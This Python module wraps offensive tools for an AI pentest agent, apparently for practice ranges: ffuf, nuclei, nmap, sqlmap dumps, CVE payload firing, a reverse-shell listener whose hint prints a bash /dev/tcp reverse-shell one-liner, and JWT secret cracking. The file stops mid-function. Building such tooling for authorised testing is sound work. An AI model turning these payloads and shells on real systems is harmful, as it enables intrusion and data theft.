"""工具层扩展（P0/P1/P2 那批）：把镜像里已有的重型工具封装成一等公民。

为什么单独一个模块而不是往 tools.py 里塞：tools.py 已经 1156 行，再塞十个
工具就是 1800 行——两种关注点（"怎么跑一条命令" 与 "怎么把 ffuf 的三千行
输出变成八行人话"）混在一起，改一边得读一边。这里放**封装**，tools.py 放
**执行**：`ToolExecutor(ToolExtras)` 一继承，`self.shell` / `self._gate` /
`self.workdir` 全都还在，封装层只管拼命令与解析输出。

三条纪律（与 tools.py 同源）：
  * **永不抛**：工具循环是模型的命脉，解析坏了就返回一句人话 + 原始片段，
    绝不把异常扔回去让整轮作废。
  * **缺工具要说清**：镜像里 `hashid` 就没有、本地开发机连 ffuf 都没有。
    缺了就返回「这个盒子没有 X，改用 shell 跑 Y」——别让模型对着空字符串
    猜是自己参数写错了。
  * **输出要能读**：ffuf 吐几千行、nuclei 吐 JSON、sqlmap 吐进度条。模型
    的上下文是钱，这里一律压成「前 N 条 + 还剩多少条」，全量落盘可 read_file。

缓存：dir_scan / nuclei_scan / port_scan 的结果按参数键存进 state_dir。
同一趟里重扫同一目标是常见浪费（模型忘了自己扫过），缓存把它变成零成本。
"""
from __future__ import annotations

import base64
import hashlib
import http.cookiejar
import json
import os
import re
import shlex
import shutil
import socket
import ssl
import subprocess
import time
import urllib.error
import urllib.parse
import urllib.request

# 与 tools.py 同一套上限。刻意不从 tools 导入：toolext 被 tools 导入，
# 反向 import 会成环（tools -> toolext -> tools）。这两个常量是纯数据，
# 复制比成环便宜，tests 钉住两边一致。
MAX_OUTPUT = 24_000

# 字典别名 -> 镜像里的真实路径（按序探测，第一个存在者胜）。
# 路径写死而不是 which：字典不是可执行文件，没有 PATH 可查。
WORDLIST_ALIASES = {
    "common": ("/opt/agent/wordlists/dirb_common.txt",
               "/usr/share/wordlists/dirb_common.txt",
               "/usr/share/dirb/wordlists/common.txt"),
    "big": ("/opt/agent/wordlists/dirb_big.txt",
            "/usr/share/wordlists/dirb/big.txt",
            "/usr/share/dirb/wordlists/big.txt"),
    "small": ("/opt/agent/wordlists/dirb_small.txt",
              "/usr/share/wordlists/dirb/small.txt",
              "/usr/share/dirb/wordlists/small.txt"),
    "vulns": ("/opt/agent/wordlists/dirb_vulns.txt",
              "/usr/share/wordlists/dirb/vulns.txt",
              "/usr/share/dirb/wordlists/vulns.txt"),
    "paths": ("/opt/agent/wordlists/paths.txt",),
    "passwords": ("/opt/agent/wordlists/passwords.txt",),
    "top10k": ("/opt/agent/wordlists/passwords_top10k.txt",),
}

# nuclei 模板库（与 tools.py 的 _templates_dir 同一套探测口径）。
_TEMPLATES_CANDIDATES = ("/opt/agent/nuclei-templates",)


def _clip(text: str, limit: int = MAX_OUTPUT) -> str:
    """截断：留头留尾，中间标掉多少字（与 tools._truncate 同语义）。"""
    text = text or ""
    if len(text) <= limit:
        return text
    half = max(1, limit // 2)
    return (text[:half] + f"\n...[{len(text) - limit} chars truncated]...\n"
            + text[-half:])


def _key(*parts) -> str:
    """缓存键：参数拼起来取 sha1 前 12 位（文件系统友好）。"""
    blob = "|".join(str(p) for p in parts)
    return hashlib.sha1(blob.encode("utf-8", "replace")).hexdigest()[:12]


class ToolExtras:
    """混入 ToolExecutor 的封装层。只用 self.* —— 不在 import 期碰 tools。"""

    # ------------------------------------------------------------- 进程执行
    def _which(self, name: str) -> str | None:
        env = os.environ.get("AGENT_" + name.upper().replace("-", "_"))
        if env and os.path.exists(env):
            return env
        return shutil.which(name)

    def _ext_run(self, argv: list, timeout: int = 90,
                 session: str = "", gate: bool = True,
                 env: dict | None = None) -> str:
        """跑一个外部程序（argv 形状，免引号地狱）。

        argv 而不是命令串是这批工具的**主要卖点**：dir_scan 的痛点一半是
        「模型手拼 `ffuf -u '…/FUZZ' -w …` 把引号写错」。argv 里没有 shell，
        也就没有引号、没有 $ 展开、没有管道转义。

        返回 tools.shell 同一套形状（exit= / stdout / stderr），外加：
          * 缺二进制 -> "X not installed here — ..." 的人话（模型看得懂下一步）
          * timeout  -> 整组击杀后返回提示（与 shell 一致）
        """
        argv = [str(a) for a in (argv or []) if a is not None]
        if not argv:
            return "(empty command)"
        prog = argv[0]
        exe = self._which(prog)
        if exe is None:
            return (f"{prog} not installed on this box — the wrapper needs it. "
                    f"Fall back to `shell` with another tool, or skip this step.")
        if gate:
            reason = self._shell_gate(" ".join(argv[1:]))
            if reason:
                return f"refused: {reason}"
        cwd = self._cwd_for(session) if hasattr(self, "_cwd_for") else None
        run_env = _scrub_env_local()
        if env:
            run_env.update({str(k): str(v) for k, v in env.items() if v})
        try:
            proc = subprocess.Popen(
                [exe] + argv[1:],
                cwd=cwd, env=run_env,
                stdout=subprocess.PIPE, stderr=subprocess.PIPE,
                start_new_session=True,
            )
        except OSError as e:
            return f"{prog} error: {e}"
        try:
            out_b, err_b = proc.communicate(timeout=max(1, int(timeout)))
        except subprocess.TimeoutExpired:
            self._kill_group(proc)
            try:
                proc.communicate(timeout=5)
            except Exception:                                   # noqa: BLE001
                pass
            return (f"(timed out after {timeout}s — narrow the target range, "
                    f"lower the rate, or pass a smaller timeout)")
        out = out_b.decode("utf-8", "replace")
        err = err_b.decode("utf-8", "replace")
        res = f"exit={proc.returncode}\n"
        if out.strip():
            res += f"--- stdout ---\n{out}\n"
        if err.strip():
            res += f"--- stderr ---\n{err}\n"
        return _clip(res)

    def _kill_group(self, proc) -> None:
        """整组击杀：超时后孙进程还占着管道时，排空输出会永久卡死。

        ToolExecutor 自己有一份同名的（MRO 上它优先），这里只是单独用
        ToolExtras 时的兜底——两处语义必须一致，tests 钉住。
        """
        try:
            import signal
            if hasattr(os, "killpg") and hasattr(os, "getpgid"):
                os.killpg(os.getpgid(proc.pid), signal.SIGKILL)
                return
        except OSError:
            pass
        try:
            proc.kill()
        except OSError:
            pass

    # --------------------------------------------------------------- 缓存
    def _cache_path(self, tag: str, *parts) -> str:
        return os.path.join(self.state_dir, f"{tag}_{_key(*parts)}.json")

    def _cache_load(self, tag: str, *parts):
        path = self._cache_path(tag, *parts)
        if not os.path.isfile(path):
            return None
        try:
            with open(path, encoding="utf-8") as fh:
                return json.load(fh)
        except (OSError, ValueError):
            return None

    def _cache_put(self, tag: str, parts, value) -> None:
        try:
            with open(self._cache_path(tag, *parts), "w",
                      encoding="utf-8") as fh:
                json.dump(value, fh, ensure_ascii=False)
        except (OSError, TypeError, ValueError):
            pass                                               # 缓存不值一次崩溃

    def _wordlist(self, name: str) -> str:
        """字典别名/路径 -> 真实路径（找不到就返回 ""，调用方说人话）。"""
        name = (name or "common").strip()
        if os.path.isfile(name):
            return name
        for cand in WORDLIST_ALIASES.get(name.lower(), (name,)):
            if os.path.isfile(cand):
                return cand
        return name if os.path.isfile(name) else ""

    # ------------------------------------------------------------ P0 工具
    def python(self, code: str, timeout: int = 40, session: str = "") -> str:
        """在靶场自带的 venv 里跑一段代码（P0-1）。

        为什么值得一个一等工具：原来写脚本要 `write_file` + `shell python3 x.py`
        两步，还常被引号与路径坑（heredoc 里的 `$`、Windows 路径反斜杠）。
        这里 code 直接交进来、落成 workdir 里的 .py 再跑——traceback 带行号、
        脚本留在盘上可复跑可 read_file，且用的是 **venv**（pwntools /
        impacket / z3 / requests 都在里面），不是系统 python。
        """
        code = (code or "").strip()
        if not code:
            return "python: empty code."
        interp = (os.environ.get("AGENT_PYTHON")
                  or (self._which("python3") if hasattr(self, "_which") else None)
                  or "/opt/venv/bin/python")
        if not os.path.exists(interp):
            for cand in ("/opt/venv/bin/python", "/usr/bin/python3",
                         "/usr/local/bin/python3"):
                if os.path.exists(cand):
                    interp = cand
                    break
        name = f"snip_{_key(code)[:8]}.py"
        path = os.path.join(self._cwd_for(session)
                            if hasattr(self, "_cwd_for") else self.workdir, name)
        try:
            with open(path, "w", encoding="utf-8") as fh:
                fh.write(code if code.endswith("\n") else code + "\n")
        except OSError as e:
            return f"python: cannot write {path}: {e}"
        # TERM=dumb：pwntools 一 import 就找 terminfo，容器里没有，
        # 于是每次 import pwn 都喷两行警告——把模型的注意力白吃掉两行。
        env = dict(os.environ)
        env.setdefault("TERM", "dumb")
        env["PYTHONUNBUFFERED"] = "1"
        saved = os.environ.get("PATH")
        os.environ["PATH"] = (os.path.dirname(interp) + os.pathsep
                              + (saved or ""))
        try:
            res = self._ext_run([interp, path], timeout=timeout, session=session)
        finally:
            if saved is None:
                os.environ.pop("PATH", None)
            else:
                os.environ["PATH"] = saved
        if "not installed" in res:
            return (f"python: no interpreter at {interp} — the venv is missing "
                    f"on this box; use `shell` with the system python.")
        return res + (f"\n(saved as {name} — re-run with: python3 {name})"
                      if f"exit=" in res else "")

    # ---------------------------------------------------------- P0 目录扫描
    def dir_scan(self, url: str, wordlist: str = "common", ext: str = "",
                 timeout: int = 90, threads: int = 40, statuses: str = "",
                 limit: int = 60, session: str = "") -> str:
        """目录/文件枚举（P0-2）：ffuf 优先，gobuster 降级。

        模型原来要手拼命令再吞几千行输出。这里返回 `path [status, size]`
        的紧凑清单，全量落盘（read_file 可取），并按 (url, 字典, ext, 状态码)
        缓存——同一趟里重扫同一目标是纯浪费。
        """
        url = (url or "").strip()
        if not url:
            return "dir_scan: missing url."
        if "FUZZ" not in url:
            url = url.rstrip("/") + "/FUZZ"
        wl = self._wordlist(wordlist)
        if not wl:
            return (f"dir_scan: wordlist {wordlist!r} not found (tried "
                    + ", ".join(WORDLIST_ALIASES.get(
                        (wordlist or "").lower(), (wordlist,))) + ").")
        parts = (url, wl, ext, statuses, threads)
        hit = self._cache_load("dirscan", *parts)
        if hit is not None:
            return self._fmt_dirscan(hit, limit, cached=True)
        res = self._ffuf(url, wl, ext, statuses, threads, timeout, session)
        rows = _parse_ffuf(res)
        if not rows:
            alt = self._gobuster(url, wl, ext, statuses, threads, timeout,
                                 session)
            rows = _parse_gobuster(alt)
            if rows:
                res = alt
        if not rows:
            # 两个引擎都没产出：多半是字典/URL 打不通，把原始输出交回去
            return ("dir_scan: no hits parsed.\n" + _clip(res, 4000))
        rows.sort(key=lambda r: (-(r[1] or 0), r[0]))
        rows = rows[:4000]
        self._cache_put("dirscan", parts, rows)
        return self._fmt_dirscan(rows, limit, cached=False)

    def _ffuf(self, url, wl, ext, statuses, threads, timeout, session):
        # 探针验真（ffuf 1.1.0）：`-of csv` 只在配 `-o 文件` 时生效，
        # 不带 -o 时 stdout 永远是给人看的表格。所以落盘再读，不赌 `-o -`。
        cwd = (self._cwd_for(session) if hasattr(self, "_cwd_for")
               else self.workdir)
        out_path = os.path.join(cwd, "ffuf_out.csv")
        try:
            os.unlink(out_path)
        except OSError:
            pass
        argv = ["ffuf", "-u", url, "-w", wl, "-t", str(threads), "-s",
                "-of", "csv", "-o", out_path]
        if ext:
            argv += ["-m", "R", "-mc", "all", "-e", _norm_ext(ext)]
        else:
            argv += ["-mc", "all"]
        if statuses:
            argv += ["-fc", statuses]
        res = self._ext_run(argv, timeout=timeout, session=session)
        try:
            with open(out_path, encoding="utf-8", errors="replace") as fh:
                return fh.read()
        except OSError:
            return res                              # 没产出：把进程输出交回去

    def _gobuster(self, url, wl, ext, statuses, threads, timeout, session):
        # 探针验真（gobuster 3.5）：`-s` 与默认 `-b 404` 冲突会直接报错
        # （"status-codes and status-codes-blacklist are both set"），
        # 必须显式 `-b ""` 把黑名单清掉。
        argv = ["gobuster", "dir", "-u", url.replace("/FUZZ", ""),
                "-w", wl, "-t", str(threads), "-q",
                "-b", "", "-s",
                statuses or "200,201,204,301,302,307,401,403,500"]
        if ext:
            argv += ["-x", _norm_ext(ext)]
        return self._ext_run(argv, timeout=timeout, session=session)

    def _fmt_dirscan(self, rows, limit: int, cached: bool) -> str:
        limit = max(1, min(int(limit or 60), 500))
        shown = rows[:limit]
        lines = [f"{len(rows)} hits" + (" (cached)" if cached else ""),
                 "", "path [status, size]"]
        for path, status, size in shown:
            lines.append(f"{path} [{status or '?'}, {size if size else '?'}]")
        if len(rows) > limit:
            lines.append(f"... +{len(rows) - limit} more "
                         f"(raise `limit`, or read_file the dump)")
        return "\n".join(lines)

    # ------------------------------------------------------- P0 nuclei 扫描
    def nuclei_scan(self, target: str, severity: str = "", tags: str = "",
                    ids: str = "", timeout: int = 80, limit: int = 40,
                    session: str = "") -> str:
        """模板扫描（P0-3）：只回解析后的命中行，结果进缓存。

        镜像里 14923 条模板齐全，模型却很少主动调——一是它不知道该填什么，
        二是全量扫的输出一眼看不到东西。这里给它一个「填 target 就行」的
        一等入口，输出压成 `[severity] id — name`。
        """
        target = (target or "").strip()
        if not target:
            return "nuclei_scan: missing target."
        parts = (target, severity, tags, ids)
        hit = self._cache_load("nuclei", *parts)
        if hit is not None:
            return self._fmt_nuclei(hit, limit, cached=True)
        tdir = self._templates_dir() if hasattr(self, "_templates_dir") else None
        # 探针验真（nuclei 3.11.1）：
        #   * 没有 `-json`，JSONL 是 `-j`；`-or` 去掉原始请求/响应，输出缩一个量级
        #   * 总时限是 `-mt 60s`（没有 -budget/-mho）——全量 14923 条模板
        #     ~210 rps 也跑不完，不给上限就是白烧
        #   * `-duc` 关更新检查：不关的话首启花 ~32s 查网络模板更新
        #   * 自动发现指向空的 /root/nuclei-templates 会 [FTL]，所以有
        #     /opt/agent/nuclei-templates 就必须显式 `-t`
        argv = ["nuclei", "-u", target, "-silent", "-nc", "-j", "-or",
                "-duc", "-mt", f"{max(10, int(timeout or 80))}s"]
        if tdir:
            argv += ["-t", tdir]
        if severity:
            argv += ["-severity", severity]
        if tags:
            argv += ["-tags", tags]
        if ids:
            argv += ["-id", ids]
        res = self._ext_run(argv, timeout=timeout, session=session)
        rows = _parse_nuclei(res)
        if not rows:
            return ("nuclei_scan: no hits."
                    + (f"\n{res[:2000]}" if "exit=" not in res else ""))
        rows.sort(key=lambda r: _SEV_RANK.get(str(r[0]).lower(), 9))
        self._cache_put("nuclei", parts, rows)
        return self._fmt_nuclei(rows, limit, cached=False)

    def _fmt_nuclei(self, rows, limit: int, cached: bool) -> str:
        limit = max(1, min(int(limit or 40), 400))
        shown = rows[:limit]
        head = f"{len(rows)} hits" + (" (cached)" if cached else "")
        lines = [head, ""]
        for sev, tid, name, at in shown:
            lines.append(f"[{sev or '?'}] {tid} — {name}"
                         + (f"  @{at}" if at else ""))
        if len(rows) > limit:
            lines.append(f"... +{len(rows) - limit} more (raise `limit`)")
        return "\n".join(lines)

    # ------------------------------------------------------------- P2 端口
    def port_scan(self, host: str, ports: str = "top", timeout: int = 120,
                  session: str = "", intensity: int = 6,
                  scripts: bool = False) -> str:
        """端口扫描（P2-3）：nmap -sV，输出压成 `port state service`。

        recon 只扫 top-50，且走的是 `nmap` 裸命令——弱模型常常连参数都拼错。
        这里给 `ports="top"|"fast"|"all"|"<spec>"` 三个常用档位。
        """
        host = (host or "").strip()
        if not host:
            return "port_scan: missing host."
        parts = (host, ports, intensity, scripts)
        hit = self._cache_load("portscan", *parts)
        if hit is not None:
            return self._fmt_ports(hit, cached=True)
        argv = ["nmap", "-sV", "-Pn", "--min-rate", "800",
                "-oG", "-", "--version-intensity", str(intensity)]
        if scripts:
            argv.append("-sC")
        if ports == "fast":
            argv += ["--top-ports", "100"]
        elif ports == "all":
            argv += ["-p", "1-65535"]
        elif ports and ports != "top":
            argv += ["-p", ports]
        else:
            argv += ["--top-ports", "1000"]
        argv.append(_host_only(host))
        res = self._ext_run(argv, timeout=timeout, session=session)
        rows = _parse_nmap_grepable(res)
        if not rows:
            return ("port_scan: nothing parsed."
                    + (f"\n{res[:2500]}" if "exit=" not in res else ""))
        self._cache_put("portscan", parts, rows)
        return self._fmt_ports(rows, cached=False)

    def _fmt_ports(self, rows, cached: bool) -> str:
        lines = [f"{len(rows)} ports" + (" (cached)" if cached else ""), ""]
        for row in rows:
            port, state, svc = row[0], row[1], row[2]
            ver = row[3] if len(row) > 3 else ""
            lines.append((f"{port}/tcp {state} {svc}"
                          + (f"  ({ver})" if ver else "")).rstrip())
        return "\n".join(lines)

    # ------------------------------------------------------- P0 CVE 直达打
    def cve_probe(self, text: str = "", cve: str = "", target: str = "",
                  limit: int = 3, timeout: int = 20,
                  session: str = "") -> str:
        """把 cve_match 命中的 payload **真发出去**（P0-4）。

        为什么值得一个工具：cve_match 只输出文字，弱模型经常看完不执行——
        它得自己把 `payload: POST /x.php` 抄成一次 http 调用，还得替换
        `{target}`。159 条库因此大部分只停在"建议"。这里直接发，回状态码 +
        正文摘要，让"已知组件题"变成可打的 PoC。

        两种用法：`text=` 喂侦察事实走指纹匹配（与 cve_match 同一套判据），
        `cve="CVE-2021-44228"` 指名直达。
        """
        entries = self._cve_db() if hasattr(self, "_cve_db") else []
        if not entries:
            return ("cve_probe: cve_db unavailable — no fingerprint library "
                    "on this box; write the request by hand.")
        want = (cve or "").strip().upper()
        if want:
            picked = [e for e in entries
                      if isinstance(e, dict)
                      and str(e.get("cve", "")).strip().upper() == want]
            if not picked:
                return (f"cve_probe: {want} is not in the offline CVE "
                        f"database ({len(entries)} entries) — try cve_match "
                        f"with the observed facts instead.")
        else:
            picked = _cve_hits(entries, text, self._pat_hit
                               if hasattr(self, "_pat_hit") else _pat_hit)
            if not picked:
                return (f"cve_probe: no fingerprint hit in {len(text or '')} "
                        f"chars — feed response headers / body snippets / "
                        f"URL paths (or pass `cve=`).")
        tgt = (target or (self._target_of(text)
                          if hasattr(self, "_target_of") and text else "")
               or "{target}")
        if tgt == "{target}":
            return ("cve_probe: no target found in the text — pass `target=` "
                    "(e.g. `http://10.0.0.5:8080`), otherwise {target} stays "
                    "literal and the request hits nothing.")
        out: list = []
        for e in picked[:max(1, min(int(limit or 3), 8))]:
            cve_id = str(e.get("cve", "?"))
            atk = str(e.get("attack", "")).strip()
            head = f"### {cve_id} | {e.get('product', '?')}"
            if atk:
                head += f"\n    attack: {atk[:200]}"
            fired = 0
            for pl in (e.get("payloads") or [])[:2]:
                if not isinstance(pl, dict):
                    continue
                res = self._fire_payload(pl, tgt, timeout, session)
                fired += 1
                head += "\n    " + res.replace("\n", "\n    ")
            if not fired:
                head += "\n    (no payload template for this entry)"
            out.append(head)
        return "\n\n".join(out)

    def _fire_payload(self, pl: dict, target: str, timeout: int,
                      session: str) -> str:
        """发一条 payload 模板：{target} 替换后走 http 工具，回状态码 + 摘要。"""
        method = str(pl.get("method", "GET")).upper()
        path = str(pl.get("path", "/")).replace("{target}", target)
        if not re.match(r"^https?://", path):
            base = target if re.match(r"^https?://", target) else "http://" + target
            path = base.rstrip("/") + ("/" + path.lstrip("/")
                                       if not path.startswith("/") else path)
        hdrs = {str(k): str(v).replace("{target}", target)
                for k, v in (pl.get("headers") or {}).items()
                if isinstance(pl.get("headers") or {}, dict)}
        data = str(pl.get("data") or "").replace("{target}", target)
        body = data
        if data and "Content-Type" not in hdrs:
            hdrs["Content-Type"] = "application/x-www-form-urlencoded"
        res = self.http(method=method, url=path, headers=hdrs or None,
                        body=body, timeout=timeout, session=session)
        return _summarise_http(res)

    # ------------------------------------------------------- P1 结构化 DB
    def sqlmap_scan(self, url: str, data: str = "", cookie: str = "",
                    dbms: str = "", level: int = 1, risk: int = 1,
                    technique: str = "", action: str = "dbs",
                    timeout: int = 180, session: str = "",
                    extra: str = "") -> str:
        """结构化封装 sqlmap（P1-2 上半）。

        sqlmap 的痛点不是"能不能跑"，是**参数长 + 会卡在交互提示上**：
        `--batch` 少了就等输入等到超时；`--dbs` 与 `--dump` 忘了写就只吐
        一句"nothing to do"。这里按 `action` 组装，并且强制带上
        `--batch --threads --retries=1`，把"卡住"这条路堵掉。

        action: dbs / tables / columns / dump / current-user / current-db /
                is-dba / banner / passwords / schema / smart
        """
        url = (url or "").strip()
        if not url:
            return "sqlmap_scan: missing url."
        argv = ["sqlmap", "-u", url, "--batch", "--retries=1",
                "--timeout", "8", "--random-agent", "--threads=4",
                "--flush-session"]
        if data:
            argv += ["--data", data]
        if cookie:
            argv += ["--cookie", cookie]
        if dbms:
            argv += ["--dbms", dbms]
        if technique:
            argv += ["--technique", technique]
        # 探针验真（sqlmap 1.7.2 Debian 包）：--risk 上限是 3；
        # --crack / --identify-waf / --exclude-search 在这个构建里不存在。
        argv += [f"--level={max(1, min(int(level or 1), 5))}",
                 f"--risk={max(1, min(int(risk or 1), 3))}"]
        acts = {
            "dbs": ["--dbs"],
            "tables": ["--tables"],
            "columns": ["--columns"],
            "dump": ["--dump"],
            "current-user": ["--current-user"],
            "current-db": ["--current-db"],
            "is-dba": ["--is-dba"],
            "banner": ["--banner"],
            "passwords": ["--passwords"],
            "schema": ["--schema"],
            "smart": ["--smart"],
            "users": ["--users"],
        }
        act = (action or "dbs").strip().lower()
        if act not in acts:
            return (f"sqlmap_scan: unknown action {action!r} — one of "
                    + ", ".join(sorted(acts)) + ".")
        argv += acts[act]
        if extra:
            argv += shlex.split(extra)
        parts = (url, data, cookie, dbms, level, risk, technique, act)
        hit = self._cache_load("sqlmap", *parts)
        if hit is not None:
            return _clip(hit, 9000) + "\n(cached)"
        res = self._ext_run(argv, timeout=timeout, session=session)
        rows = _parse_sqlmap(res)
        if rows:
            body = f"{len(rows)} lines of interest\n\n" + "\n".join(rows)
            self._cache_put("sqlmap", parts, body)
            return _clip(body, 9000)
        return _clip(res, 6000)

    def db_query(self, engine: str = "sqlite", host: str = "",
                 port: int = 0, user: str = "", password: str = "",
                 database: str = "", sql: str = "", timeout: int = 30,
                 session: str = "") -> str:
        """一次性查询：sqlite 文件 / mysql / psql / redis（P1-2 的下半）。

        拿到凭据之后"连上去看一眼"是高频动作，而手拼 `mysql -h … -e '…'`
        的引号嵌套是弱模型最容易写错的地方（单引号里塞单引号）。这里参数
        分开交，命令由本层拼。
        """
        sql = (sql or "").strip()
        if not sql:
            return "db_query: missing sql."
        eng = (engine or "sqlite").strip().lower()
        argv: list
        if eng in ("sqlite", "sqlite3", "db"):
            path = database or host
            if not path:
                return ("db_query: engine=sqlite needs `database=` (a .db "
                        "file path in your workdir).")
            if not os.path.exists(self._resolve(path, session)
                                  if hasattr(self, "_resolve") else path):
                return (f"db_query: no such file: {path} — download/copy it "
                        f"first (e.g. `shell` with scp/curl), then query it.")
            argv = ["sqlite3", path, sql]
        elif eng in ("mysql", "mariadb"):
            argv = ["mysql", f"-h{host or '127.0.0.1'}"]
            if port:
                argv.append(f"-P{port}")
            if user:
                argv.append(f"-u{user}")
            if password:
                argv.append(f"-p{password}")
            if database:
                argv.append(database)
            argv += ["-e", sql]
        elif eng in ("psql", "postgres", "postgresql"):
            env = {k: v for k, v in (("PGHOST", host), ("PGPORT", str(port or "")),
                                     ("PGUSER", user), ("PGPASSWORD", password),
                                     ("PGDATABASE", database)) if v}
            return self._ext_run(
                ["psql", "-tA", "-F", "\t", "-c", sql],
                timeout=timeout, session=session, gate=False, env=env)
        elif eng in ("redis",):
            argv = ["redis-cli", "-h", host or "127.0.0.1"]
            if port:
                argv += ["-p", str(port)]
            argv += _redis_args(sql)
        else:
            return (f"db_query: unknown engine {engine!r} — use sqlite / "
                    f"mysql / psql / redis.")
        return self._ext_run(argv, timeout=timeout, session=session)

    # --------------------------------------------------- P1 反向 shell 监听
    def listen(self, port: int = 4444, timeout: int = 60,
               save_to: str = "", send: str = "",
               session: str = "") -> str:
        """反向 shell 监听器：收下连接、把收到的字节转成人话（P1-3 上半）。

        为什么值得一个工具：原来收反向 shell 要 `nc -lvnp 4444` 走 shell
        的**前台**模式，于是命令一直占着不返回、模型只能干等超时——而反向
        shell 本来就要等靶子回连。这里 socket 层自己 accept，收够就返回。
        """
        port = int(port or 4444)
        import socket as _socket
        state = self._ext_state()
        key = f"listen:{session or '_'}:{port}"
        srv = state.get(key)
        if srv is None:
            try:
                srv = _socket.socket(_socket.AF_INET, _socket.SOCK_STREAM)
                srv.setsockopt(_socket.SOL_SOCKET, _socket.SO_REUSEADDR, 1)
                srv.bind(("0.0.0.0", port))
                srv.listen(1)
                srv.settimeout(0)
                state[key] = srv
            except OSError as e:
                return f"listen: cannot bind :{port}: {e}"
        conn = state.get(key + ":conn")
        if conn is None:
            try:
                srv.settimeout(max(1, int(timeout)))
                conn, addr = srv.accept()
            except (_socket.timeout, TimeoutError):
                return (f"listen: nothing connected to :{port} within "
                        f"{timeout}s — start the reverse shell on the target "
                        f"(e.g. `bash -c 'bash -i >& /dev/tcp/{_hit_host(session)}/"
                        f"{port} 0>&1'`), then call listen again.")
            except OSError as e:
                return f"listen: accept failed: {e}"
            finally:
                try:
                    srv.settimeout(0)
                except OSError:
                    pass
            conn.settimeout(max(1, int(timeout)))
            state[key + ":conn"] = conn
            note = f"listener :{port} <- {addr[0]}:{addr[1]}\n"
            if send:
                try:
                    conn.sendall(send.encode("utf-8", "replace"))
                except OSError:
                    pass
        else:
            note = f"listener :{port} (existing connection)\n"
            if send:
                try:
                    conn.sendall(send.encode("utf-8", "replace"))
                except OSError:
                    pass
        got = _read_some(conn, timeout)
        if save_to:
            try:
                path = (self._resolve(save_to, session)
                        if hasattr(self, "_resolve") else save_to)
                with open(path, "ab") as fh:
                    fh.write(got)
                note += f"(appended {len(got)} bytes -> {save_to})\n"
            except OSError as e:
                note += f"(save_to failed: {e})\n"
        if not got:
            return note + "(no bytes yet — the shell may still be connecting; " \
                          "call listen again with `send=` to poke it)"
        return note + "--- received ---\n" + _clip(
            got.decode("utf-8", "replace"), 8000)

    # ------------------------------------------------- P1 持久 shell 会话
    def shell_session(self, command: str = "", timeout: int = 120,
                      session: str = "", kill: bool = False,
                      show_env: bool = False) -> str:
        """持久 bash 会话：环境变量与 shell 状态跨调用保留（P1-3 下半）。

        `shell` 每次都是 `bash -lc` 新进程，只持久 cwd——于是"export 完再
        用"、"cd 进目录后跑一串命令"这类多步交互每次都得重做一遍前置。
        这里给一个真常驻的 bash：写进它的 stdin、从它的 stdout 读回来，
        用哨兵行切分应答。

        哨兵而不是提示符：交互 bash 的提示符带颜色/长度/主机名，正则切分
        迟早出错；`echo __QZZ_<seq>_<rc>__` 是确定的、可数出现的。
        """
        state = self._ext_state()
        key = f"sh:{session or '_'}"
        if kill:
            proc = state.pop(key, None)
            if proc is not None:
                for pipe in (getattr(proc, "stdin", None),
                             getattr(proc, "stdout", None)):
                    try:
                        if pipe is not None:
                            pipe.close()
                    except (OSError, ValueError):
                        pass
                self._kill_group(proc)
                try:
                    proc.wait(timeout=3)
                except Exception:                               # noqa: BLE001
                    pass
                return f"session {key} closed"
            return f"session {key}: nothing to close"
        if state.get(key) is None:
            state[key] = self._spawn_bash(session)
        proc = state[key]
        if proc is None:
            return ("shell_session: cannot spawn a persistent bash here — "
                    "use `shell` instead.")
        if not (command or "").strip() and not show_env:
            return (f"persistent bash session `{key}` ready "
                    f"(cwd={self._cwd_for(session) if hasattr(self, '_cwd_for') else '?'}). "
                    f"Send commands with `command=`; exports persist. "
                    f"Close it with kill=true.")
        seq = state.get("shseq", 0) + 1
        state["shseq"] = seq
        marker = f"__QZZ_{seq}_"
        payload = (command if (command or "").strip() else "env")
        # `$__rc` 必须用双引号：单引号里不展开，哨兵会打出字面量
        # `$__rc` 而不是退出码，判据（marker+数字+__END__）永远匹配不上。
        # 本机没有 bash 时这条路径走不到——服务器端测试咬出来的。
        line = (f"{payload}\n__rc=$?\nprintf '%s%s%s\\n' '{marker}' "
                f"\"$__rc\" '__END__'\n")
        try:
            proc.stdin.write(line.encode("utf-8", "replace"))
            proc.stdin.flush()
        except (OSError, ValueError) as e:
            state.pop(key, None)
            return f"shell_session: session died ({e}) — retry (it respawns)"
        got = _read_until(proc, marker, timeout)
        if got is None:
            return (f"shell_session: timed out after {timeout}s waiting for "
                    f"the sentinel — the command may still be running; the "
                    f"session is kept, send the next command or kill=true")
        body, rc = _split_sentinel(got, marker)
        return _clip(f"exit={rc}\n" + (body or "(no output)"))

    def _spawn_bash(self, session: str):
        """起一个常驻 bash（stdin/stdout 管道）。起不来就返回 None。"""
        import subprocess as _sp
        cwd = self._cwd_for(session) if hasattr(self, "_cwd_for") else self.workdir
        env = _scrub_env_local()
        env["TERM"] = "dumb"
        try:
            return _sp.Popen(
                [self.shell_bin if hasattr(self, "shell_bin") else "bash", "-i"],
                cwd=cwd, env=env,
                stdin=_sp.PIPE, stdout=_sp.PIPE, stderr=_sp.STDOUT,
                start_new_session=True, bufsize=0)
        except OSError:
            return None

    # ---------------------------------------------------------- P2 JWT/哈希
    def jwt_probe(self, token: str, secret: str = "",
                  wordlist: str = "top10k") -> str:
        """JWT 解码 + 弱密钥爆破（P2-1）。零依赖：PyJWT 不在镜像里，自己拆。

        三件事一次给：解出 header/payload（`alg=none` 与弱签名当场标出来）、
        用字典试 HMAC 密钥、把 payload 里的 claim 摊平——`role=admin` 这种
        提权入口就藏在 payload 里。
        """
        tok = (token or "").strip()
        if not tok:
            return "jwt_probe: missing token."
        parts = tok.split(".")
        if len(parts) < 2:
            return (f"jwt_probe: not a JWT ({len(parts)} dot-separated part"
                    f"{'s' if len(parts) != 1 else ''}) — a JWT is "
                    f"header.payload[.signature].")
        head = _b64url_json(parts[0])
        body = _b64url_json(parts[1]) if len(parts) > 1 else None
        if head is None and body is None:
            return "jwt_probe: header/payload are not valid base64url."
        sig = parts[2] if len(parts) > 2 else ""
        lines: list = []
        alg = str((head or {}).get("alg", "?"))
        lines.append(f"header : {json.dumps(head, ensure_ascii=False)}")
        lines.append(f"payload: {json.dumps(body, ensure_ascii=False)}")
        warn: list = []
        if str(alg).lower() == "none":
            warn.append("alg=none —— 签名可省：改 header 就能冒充，"
                        "这是最常见的一个入口")
        if not sig and str(alg).lower() != "none":
            warn.append("没有签名列 —— 同上，验签可跳过")
        cracked = ""
        if sig and str(alg).upper().startswith("HS"):
            cracked = _hs_crack(tok, secret, wordlist, self)
            if cracked:
                lines.append(f"secret : {cracked}")
